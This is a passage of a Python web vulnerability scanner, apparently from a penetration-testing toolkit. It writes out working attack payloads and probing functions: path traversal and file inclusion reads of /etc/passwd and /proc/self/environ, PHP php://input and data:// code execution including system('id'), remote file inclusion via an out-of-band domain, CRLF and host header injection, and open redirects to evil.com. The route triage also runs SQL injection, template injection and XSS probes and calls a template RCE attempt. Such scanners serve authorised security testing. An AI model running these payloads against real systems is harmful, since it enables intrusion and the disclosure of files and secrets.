    "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "/etc/passwd",
    "file:///etc/passwd",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://input",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+",  # <?php system('id');?>
    "/proc/self/environ",
    "/proc/self/cmdline",
    "C:\\Windows\\System32\\drivers\\etc\\hosts",
    "C:/Windows/System32/drivers/etc/hosts",
]

FILE_PARAMS = [
    "file", "path", "page", "template", "view", "document",
    "include", "load", "read", "dir", "folder", "src", "source",
    "filename", "name", "resource", "action", "module",
]

LFI_PATTERNS = [
    PASSWD_RE,       # passwd-shaped lines, not a bare "root:"
    HOSTS_RE,        # 127.0.0.1 localhost
    re.compile(r"\[boot loader\]", re.I),
]

PATH_TRAVERSAL_PAYLOADS += [
    "../../../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%252f..%252f..%252f..%252fetc%252fpasswd",
    "..%c0%af..%c0%af..%c0%afetc/passwd",
    "..%e0%80%af..%e0%80%afetc/passwd",
    "..%5c..%5c..%5cwindows%5cwin.ini",
    "..\\..\\..\\windows\\win.ini",
    "....\\....\\....\\windows\\win.ini",
    "..%2f..%2f..%2fproc%2fself%2fenviron",
    "..%2f..%2f..%2fWEB-INF%2fweb.xml",
    "..%2f..%2f..%2fapplication.properties",
    "/etc/passwd%00",
    "/etc/passwd%00.jpg",
    "php://filter/convert.base64-encode/resource=index.php",
    "file:///etc/passwd",
    "expect://id",
    "..%2f..%2f..%2fetc%2fpasswd",
    "..%5c..%5c..%5cwindows%5cwin.ini",
    "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "....//....//....//etc/passwd",
    "/%2e%2e/%2e%2e/etc/passwd",
]

def test_php_wrappers(url: str, session: requests.Session, params: List[Dict],
                     oob=None, oob_domain: str = None):
    """Prove PHP filter source disclosure and wrapper code execution."""
    marker = "rt" + uuid.uuid4().hex[:10]
    names = list({p["name"] for p in params} | set(FILE_PARAMS))[:8]
    for param in names:
        # php://filter source disclosure
        payload = "php://filter/convert.base64-encode/resource=index.php"
        try:
            r = session.get(_with_param(url, param, payload), verify=False,
                            timeout=8)
            body = r.text or ""
            source = "<?php" in body
            if not source:
                match = re.search(r"[A-Za-z0-9+/]{80,}={0,2}", body)
                if match:
                    try:
                        source = b"<?php" in base64.b64decode(match.group(0))
                    except Exception:
                        source = False
            if source:
                finding("CRITICAL", f"PHP filter source disclosure: {param}",
                        _with_param(url, param, payload), payload,
                        body[:300])
        except Exception:
            pass

        # php://input execution; body must be valid PHP.
        php = f'<?php echo "{marker}"; ?>'
        try:
            r = session.post(url, params={param: "php://input"}, data=php,
                             verify=False, timeout=8)
            text = r.text or ""
            if marker in text and php not in text:
                finding("CRITICAL", f"PHP php://input execution: {param}", url,
                        "php://input", text[:300])
        except Exception:
            pass

        # data:// execution fallback.
        encoded = base64.b64encode(php.encode()).decode()
        data_url = f"data://text/plain;base64,{encoded}"
        try:
            r = session.get(_with_param(url, param, data_url), verify=False,
                            timeout=8)
            text = r.text or ""
            if marker in text and php not in text and data_url not in text:
                finding("CRITICAL", f"PHP data:// execution: {param}",
                        _with_param(url, param, data_url), data_url,
                        text[:300])
        except Exception:
            pass

    if oob_domain:
        token = oob.token("rfi") if oob is not None else marker
        payload = f"http://{token}.{oob_domain}/rfi.txt"
        for param in names[:4]:
            try:
                session.get(_with_param(url, param, payload), verify=False,
                            timeout=8)
            except Exception:
                pass
        if oob is not None:
            hit = oob.wait(token, timeout=10)
            if hit:
                finding("CRITICAL", "Remote file inclusion confirmed via OOB",
                        url, payload, json.dumps(hit)[:400])


def test_path_traversal(url: str, session: requests.Session, params: List[Dict]):
    """Test for path traversal and LFI with a benign baseline guard."""
    # Combine discovered params + known file params
    all_params = list({p["name"] for p in params} | set(FILE_PARAMS))

    for param_name in all_params:
        try:
            baseline = session.get(_with_param(url, param_name, "readme.txt"),
                                   verify=False, timeout=8)
            baseline_text = baseline.text or ""
        except Exception:  # noqa: BLE001
            baseline_text = ""
        for payload in PATH_TRAVERSAL_PAYLOADS[:16]:
            try:
                test_url = _with_param(url, param_name, payload)
                r = session.get(test_url, verify=False, timeout=8)
                body = r.text or ""
                match = next((m for m in (p.search(body) for p in LFI_PATTERNS)
                              if m), None)
                if match is None or match.re.search(baseline_text):
                    continue
                start = max(0, match.start() - 20)
                finding("CRITICAL", f"Path Traversal/LFI: {param_name}",
                        test_url, payload, body[start:start + 220])
                break
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# CRLF Injection
# ─────────────────────────────────────────────────────────

CRLF_PAYLOADS = [
    "%0d%0aSet-Cookie:crlfinjected=1",
    "%0aSet-Cookie:crlfinjected=1",
    "\r\nSet-Cookie:crlfinjected=1",
    "%0d%0aX-CRLF-Injected:true",
    "%0d%0a%0d%0a<script>alert(1)</script>",
    "/%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a<svg onload=alert(1)>",
]

CRLF_PARAMS = ["next", "url", "redirect", "redirect_uri", "return", "returnTo",
               "return_url", "returnURL", "goto", "continue", "dest", "destination"]

CRLF_PAYLOADS += [
    "%0d%0aLocation:%20https://evil.example/",
    "%0d%0aX-XSS-Protection:0",
    "%0d%0a%0d%0a<svg/onload=alert(1)>",
]

def test_crlf(url: str, session: requests.Session):
    """CRLF injection: fire only when an injected header appears in
    the attack response but not the control response."""
    for param in CRLF_PARAMS:
        for payload in CRLF_PAYLOADS[:7]:
            try:
                test_url = _with_param(url, param, payload)
                r = session.get(test_url, verify=False, timeout=8, allow_redirects=False)
                # Only fire when an injected header actually appears
                if "crlfinjected" in str(r.headers).lower() or "X-CRLF-Injected" in r.headers:
                    finding("HIGH", f"CRLF Injection via {param}",
                            test_url, payload,
                            f"injected header: {dict(r.headers)}")
                    return   # dedupe
                # No body-based response-splitting heuristic: every SPA
                # reflects markup; only an injected header is evidence.
            except Exception:
                continue



# ─────────────────────────────────────────────────────────
# Host Header Injection (Password Reset Poisoning)
# ─────────────────────────────────────────────────────────

def test_host_header_injection(url: str, session: requests.Session,
                               oob_domain: str = None, oob=None):
    """Host header injection: differential against a benign control host."""
    from urllib.parse import urlparse
    tokens = []
    for attack_value in [
        f"evil-{uuid.uuid4().hex[:6]}.attacker.example",
        f"attacker-{uuid.uuid4().hex[:6]}.evil",
        "127.0.0.1:9999",
    ]:
        control_host = f"ctrl-{uuid.uuid4().hex[:8]}.invalid"
        try:
            r_attack = session.get(url, headers={"Host": attack_value},
                                   verify=False, timeout=8, allow_redirects=False)
            r_ctrl = session.get(url, headers={"Host": control_host},
                                 verify=False, timeout=8, allow_redirects=False)
        except Exception:
            continue
        atk_txt = r_attack.text or ""
        ctl_txt = r_ctrl.text or ""
        if attack_value in atk_txt and attack_value not in ctl_txt:
            delta = abs(len(atk_txt) - len(ctl_txt))
            if delta > 50 or r_attack.status_code != r_ctrl.status_code:
                finding("HIGH", f"Host header injection: {attack_value}",
                        url, attack_value,
                        f"delta={delta} | status={r_attack.status_code} vs {r_ctrl.status_code}")
                return



# ─────────────────────────────────────────────────────────
# Open Redirect
# ─────────────────────────────────────────────────────────

REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "//evil.com/%2F..",
    "\\\\evil.com",
    "/\\evil.com",
    "https:evil.com",
    "https://evil.com@trusted.com",
    "https://trusted.com.evil.com",
    "/%09/evil.com",
    "/%2F%2Fevil.com",
    "javascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
]

REDIRECT_PARAMS = ["next", "url", "redirect", "redirect_uri", "redirect_url",
                   "return", "returnTo", "goto", "continue", "dest", "destination",
                   "target", "redir", "ref", "referrer", "forward"]

REDIRECT_PAYLOADS += [
    "//evil.example",
    "https://evil.example",
    "/%09/evil.example",
    "https:evil.example",
    "\\evil.example",
]

def test_open_redirect(url: str, session: requests.Session, oob=None):
    """Test for open redirects in common redirect params."""
    if oob is not None:
        for param in REDIRECT_PARAMS[:8]:
            token = oob.token("redirect")
            payload = oob.url(token)
            try:
                test_url = _with_param(url, param, payload)
                r = session.get(test_url, verify=False, timeout=8,
                                allow_redirects=False)
                loc = r.headers.get("Location", "") or ""
                if token in loc or oob.payload in loc:
                    finding("HIGH", f"Open redirect to OOB callback via {param}",
                            test_url, payload, f"Location: {loc[:300]}")
                    break
            except Exception:  # noqa: BLE001
                pass
        return
    for param in REDIRECT_PARAMS:
        for payload in REDIRECT_PAYLOADS[:13]:
            try:
                test_url = _with_param(url, param, payload)
                r = session.get(test_url, verify=False, timeout=8, allow_redirects=False)

                loc = r.headers.get("Location", "")
                if "evil.com" in loc or "javascript:" in loc.lower() or "data:" in loc.lower():
                    finding("HIGH", f"Open Redirect via {param}",
                            test_url, payload, f"Location: {loc}")
            except Exception:
                pass


def test_host_header_oob(url: str, session: requests.Session, oob):
    token = oob.token("host")
    try:
        session.get(url, headers={"Host": oob.host(token)},
                    verify=False, timeout=8, allow_redirects=False)
    except Exception:  # noqa: BLE001
        pass
    hit = oob.wait(token, timeout=10)
    if hit:
        finding("CRITICAL", "Host header injection confirmed via OOB", url,
                oob.host(token), json.dumps(hit)[:400])


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

ROUTE_LIMIT = 15
ROUTE_PARAM_LIMIT = 5
UNSAFE_ROUTE = re.compile(
    r"(logout|signout|delete|remove|destroy|reset|revoke|unsubscribe|"
    r"deactivate|checkout|pay|payment|transfer|withdraw|refund|"
    r"change-password|reset-password|password-reset|verify|activate|"
    r"chat|stream|events|sse|socket|poll|notification|subscribe|feed|listen)",
    re.I)


def _route_urls(base: str, routes) -> List[str]:
    """Turn discovered route records into read-only GET URLs.

    Only GET is exercised here: discovered POST/PUT/PATCH/DELETE routes are
    not safe to probe without an explicit state-change opt-in. Placeholder
    path segments are replaced with "1"; query parameters are seeded with a
    benign value so discover_params() can exercise them.
    """
    parameterized, seen = [], set()
    for route in routes or []:
        if isinstance(route, str):
            method, path, params = "GET", route, []
        else:
            method = str(route.get("method") or "GET").upper()
            path = route.get("path") or route.get("url") or ""
            params = route.get("params") or []
        if method != "GET" or not path:
            continue
        if UNSAFE_ROUTE.search(path):
            continue
        path = re.sub(r"\$\{[^}]+\}", "1", path)
        path = re.sub(r"\{[^}]+\}", "1", path)
        path = re.sub(r":[A-Za-z_][A-Za-z0-9_]*", "1", path)
        url = path if path.startswith(("http://", "https://")) else urljoin(base, path)
        if "?" not in url and params:
            query = {str(p): "test" for p in params[:10]
                     if p and not str(p).startswith("{")}
            if query:
                url += "?" + urlencode(query)
        if url in seen or url.rstrip("/") == (base or "").rstrip("/"):
            continue
        seen.add(url)
        if "?" in url or params:
            parameterized.append(url)
    return parameterized[:ROUTE_LIMIT]


def _test_url(url: str, session, oob, oob_domain, test_xxe_upload: bool):
    ok, reason = probe_reachable(session, url)
    if not ok:
        unreachable_report(__name__, url, reason)
        return

    print(f"\n\033[1;35m[*] Injection → {url}\033[0m")
    params = discover_params(url, session)
    print(f"   Discovered {len(params)} parameters")

    test_xss(url, session, params)
    test_sqli(url, session, params)
    test_sqli_entrypoints(url, session)
    test_xxe(url, session, oob=oob)
    test_ssti(url, session, params)
    test_ssti_body(url, session)
    test_path_traversal(url, session, params)
    test_php_wrappers(url, session, params, oob=oob,
                      oob_domain=oob_domain)
    test_crlf(url, session)
    test_open_redirect(url, session, oob=oob)
    test_host_header_injection(url, session, oob_domain)
    if oob is not None:
        test_host_header_oob(url, session, oob)

    if test_xxe_upload:
        for upload_path in ["/upload", "/api/upload", "/files/upload", "/avatar"]:
            test_xxe_svg_upload(urljoin(url, upload_path), session, oob=oob)


ROUTE_PROBES = [
    ("'--", "sqli"),
    ("{{7331*7}}", "ssti"),
    ("<script>alert(1)</script>", "xss"),
    ("../../../../etc/passwd", "lfi"),
]


def _test_route(url: str, session, oob, oob_domain):
    """Bounded triage on a discovered route: four high-signal probes/param."""
    print(f"\n\033[1;35m[*] Injection route → {url}\033[0m")
    ok, reason = probe_reachable(session, url)
    if not ok:
        return

    params = [p for p in discover_params(url, session)
              if p.get("type") == "get"][:ROUTE_PARAM_LIMIT]
    if not params:
        return
    print(f"   Discovered {len(params)} route parameters")
    try:
        baseline = session.get(url, verify=False, timeout=8).text or ""
    except Exception:  # noqa: BLE001
        baseline = ""

    for param in params:
        hit = False
        for payload, kind in ROUTE_PROBES:
            if hit:
                break
            try:
                probe_url = _with_param(url, param["name"], payload)
                r = session.get(probe_url, verify=False, timeout=8)
                text = r.text or ""
            except Exception:  # noqa: BLE001
                continue

            if kind == "sqli" and any(
                    re.search(pat, text, re.IGNORECASE)
                    for pat in SQLI_ERROR_PATTERNS):
                finding("CRITICAL",
                        f"SQL Injection (error-based): {param['name']}",
                        probe_url, payload, text[:300])
                hit = True
            elif kind == "ssti" and "51317" in text and "51317" not in baseline:
                engine = _ssti_refine_engine(url, session, param, "Jinja2/Twig")
                finding("CRITICAL", f"SSTI ({engine}): {param['name']}",
                        probe_url, payload,
                        f"Response contained '51317' — template evaluated")
                _ssti_try_rce(url, session, param, engine)
                hit = True
            elif kind == "xss" and payload in text and payload not in baseline:
                finding("HIGH", f"Reflected XSS: {param['name']}",
                        probe_url, payload, text[:300])
                hit = True
            elif kind == "lfi" and PASSWD_RE.search(text) \
                    and not PASSWD_RE.search(baseline):
                finding("CRITICAL", f"Path Traversal/LFI: {param['name']}",
                        probe_url, payload, text[:300])
                hit = True


def run(targets: List[str], auth_token: str = None, oob_domain: str = None,
        test_xxe_upload: bool = True, oob=None, routes=None):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    route_urls = []
    for target in targets:
        route_urls.extend(_route_urls(target, routes))

    # With discovered routes, the SPA root usually has no parameters and its
    # full payload suite is both slow and low-yield; triage routes instead.
    for target in targets:
        if route_urls and "?" not in target:
            continue
        _test_url(target, session, oob, oob_domain, test_xxe_upload)

    seen = set(targets)
    for url in route_urls:
        if url in seen:
            continue
        seen.add(url)
        _test_route(url, session, oob, oob_domain)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
